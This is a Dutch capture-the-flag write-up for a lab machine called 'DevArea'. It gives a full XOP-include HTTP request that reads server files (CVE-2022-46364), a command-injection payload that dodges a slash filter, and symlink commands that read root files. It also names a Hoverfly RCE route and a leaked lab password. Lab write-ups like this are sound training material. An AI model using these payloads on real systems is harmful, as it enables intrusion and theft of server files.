#import "/template.typ": article

#document(
  "/writeups/dev-area.html",
  title: "DevArea",
  date: datetime(year: 2026, month: 3, day: 29),
  keywords: ("linux", "medium"),
)[
  #show: article

  In de initiële enumeratie kom ik het volgende tegen:

  - Een company website, hier zit wel een login knop op maar niks werkt/wordt
    ingeladen
  - Een jetty server op `:8080`, `jetty@v9.4.27`
  - Hoverfly login pagina op `:8888`
  - Een proxy server van iets op `:8500`
    - Lezen naar wat hoverfly nou doet lijkt het er op dat het een proxy server
      aanbied. Ik vermoed dus dat `:8888` en `:8500` beide onderdeel zijn van
      hoverfly.
    - Calls maken met de proxy server geeft `407 Proxy authentication required`
      terug

  = CVE-2025-54123

  Met wat rondzoeken vind ik #link(
    "https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-r4h8-hfp2-ggmf",
  )[CVE-2025-54123]. Ik weet nog niet wat de versie van hoverfly is maar dit is
  waard om te proberen.

  Snelle test later en dit lijkt niet te werken. Krijg een 401 als repsonse wat
  anders is dan de verwachte response vanuit de advisory.

  De exploit lokaal gevalideerd zodat ik zeker weet dat het command werkt.
  Lokaal kan ik een vatbare versie exploiteren maar dit werkt niet met de
  devarea box. Dit is dus een verkeerde vector en ik moet iets anders proberen.

  = Nmap

  Ik heb niet goed naar de nmap output gekeken. Er is een FTP server die
  `anonymous` login ondersteund. Op deze FTP server vind ik een
  `employee-service.jar` bestand.

  = CVE-2022-46364

  Dit lijkt wel een goede richting te zijn. Hiermee heb ik een exploit te pakken
  met local file-read. Hiervoor moet wel een heel specifiek request opgebouwd
  worden.

  ```http
  POST /employeeservice HTTP/1.1
  Host: devarea.htb:8080
  User-Agent: curl/8.15.0
  Accept: */*
  Content-Type: multipart/related; boundary="MIME_boundary"; type="application/xop+xml"; start="example@example.com>"; start-info="text/xml"
  Content-Length: 667
  Connection: close

  --MIME_boundary
  Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
  Content-Transfer-Encoding: 8bit
  Content-ID: <example@example.com>

  <soapenv:Envelope
  	xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
  	xmlns:xop="http://www.w3.org/2004/08/xop/include"
  	xmlns:tns="http://devarea.htb/">
  <soapenv:Header/>
  <soapenv:Body>
  	<tns:submitReport>
  		<arg0>
  			<employeeName>freckles</employeeName>
  			<department>
  				<xop:Include href="file:///etc/passwd" />
  			</department>
  			<content>test</content>
  			<confidential>false</confidential>
  		</arg0>
  	</tns:submitReport>
  </soapenv:Body>
  </soapenv:Envelope>

  --MIME_boundary--
  ```

  #quote[
    De `xop:Include` kan hier gebruikt worden om bestanden op de server uit te
    lezen. Als ik de documentatie goed lees zou puur de
    `Content-Type: application/xop+xml` genoeg moeten zijn.
  ]

  = Foothold

  ```bash
  # /etc/passwd
  root:x:0:0:root:/root:/bin/bash
  dev_ryan:x:1001:1001::/home/dev_ryan:/bin/bash
  ```

  De eerdere POC werkt ook met file listing! Dit maakt het zoeken naar
  interessante bestanden een stuk makkelijker.

  Met zoeken naar waar info draait en hoe het draait het volgende geprobeerd:

  - Kijken voor een `/etc/nginx`, dit is er niet
  - `/var/www/html` folder bekeken en hier staat alleen de company website
  - `/opt` Hier vind ik de employeeservice en hoverfly
    - Dit draait dus niet (_waarschijnlijk_) via een docker container
  - `/etc/systemd/system` of het misschien via systemd gestart wordt
    - Hier kom ik zowel een `employee-service.service` en `hoverfly.service`
      tegen

  ```service
  # employee-service.service
  [Service]
  User=dev_ryan
  ExecStart=/usr/lib/jvm/java-8-openjdk-amd64/bin/java -jar /opt/EmployeeService/target/employee-service.jar
  ```

  ```service
  # Hoverfly service
  [Service]
  User=dev_ryan
  Group=dev_ryan
  ExecStart=/opt/HoverFly/hoverfly -add -username admin -password O7IJ27MyyXiU -listen-on-host 0.0.0.0
  ```

  In de hoverfly service staan de auth gegevens en nu kan ik daar dus inloggen
  met `admin:O7IJ27MyyXiU`, dit kan ik waarschijnlijk ook voor de proxy
  gebruiken. Maar ook voor het endpoint uit de eerste CVE.

  Jep, hiermee hebben we een RCE te pakken via CVE-2025-54123! Simpele revshell
  later en we hebben toegang

  = Privesc

  Rondkijkend kom ik het volgende tegen:

  - Met `sudo -l` zien we dat we syswatch commando's mogen uitvoeren
  - In `~` staat ook een zipfile met de contents van een syswatch service
    - via `ss -tnlp` zie ik dat de service ook daadwerkelijk op poort `:7777`
      draait
    - Via de proxy kunnen we deze benaderen
    - Dit is een Flask applicatie

  In de zipfile staat ook een hash voor de inlog op deze service welke te kraken
  is naar `admin`, veel GPU-cycles om dus achter de `admin:admin` log in te
  komen.

  == Session overname

  We weten dat de GUI draait en uit de service kunnen we de secret key halen
  voor flask. Wat dus kan is:

  - Dit lokaal draaien, we hebben immers de code
  - Hierbij de secret voor flask identiek maken aan de server
  - Eenmaal lokaal ingelogd de `session` cookie kopiëren naar de target
  - Omdat de secrets hetzelfde zijn hebben we nu een valide sessie

  In de code kijkend voor de `app.py` van deze flask service zit er een heel
  mooi service status endpoint die een `subprocess.run` doet. Waarschijnlijk
  hebben we hiermee rce te pakken.

  Met pijn en moeite kunnen we hier de whitelist omzeilen. Misschien kunnen we
  de code zo ver krijgen om een `script.sh` toe te voegen die we dan als root
  kunnen uitvoeren.

  Dit uiteindelijk gedaan door als de shell van `dev_ryan` een bestand in
  `/tmp/fff/script` aan te maken om mijn hele payload in op te slaan. Dan kon ik
  via het volgende dit script aanroepen:

  ```
  POST /service-status
  service=meuk||bash -c "$(pwd|cut -c1-1)tmp$(pwd|cut -c1-1)fff$(pwd|cut -c1-1)script"
  ```

  #quote[
    - `service=meuk` zorgt ervoor dat het klapt waardoor alles na `||` draait
    - `bash -c ""` bevat het path naar het script
    - via `$(pwd | cut -c-1)` krijg je een `/`
      - Kunnen niet direct een slash gebruiken omdat de server dit filtered.
  ]

  Hier een revshell in zetten en we hebben toegang tot de `syswatch` user en
  alles waar deze user bij mag.

  == Via de conf?

  Verder kijkend naar de code in de shell scripts zie ik dat voor het monitoren
  van de logs plugin er een `syswatch.conf` bestand gesourced wordt in bash. Nu
  vermoed ik dat de syswatch user waar ik toegang tot heb weten te krijgen via
  bovenstaande dit bestand kan aanpassen. Dan kan ik hier dus logica inzetten
  die uitgevoerd wordt en dan heb ik waarschijnlijk mijn privesc te pakken.

  == Via logs en symlinks

  Na verder valideren, de `syswatch/logs` folder is lees en schrijfbaar. Met een
  symlink hier naar `/root` zou in theorie root bestanden uitgelezen kunnen
  worden maar er zit validatie op symlinks. Deze moeten verwijzen naar een
  bestand in de `syswatch/logs` folder. Hierbij wordt niet gekeken naar het
  bestand waar het naar verwijst.

  Kortom, een symlink die naar een andere symlink in de `syswatch/logs`
  verwijst. Deze tweede symlink verwijst dan naar de root folder en nu kan ik
  bestanden uit de root folder lezen.

  Als `syswatch`:

  ```bash
  ln -s /root/root.txt a.log
  ln -s a.log b.log
  ```

  Als `dev_ryan`:

  ```bash
  sudo /opt/syswatch/syswatch.sh b.log
  ```
]
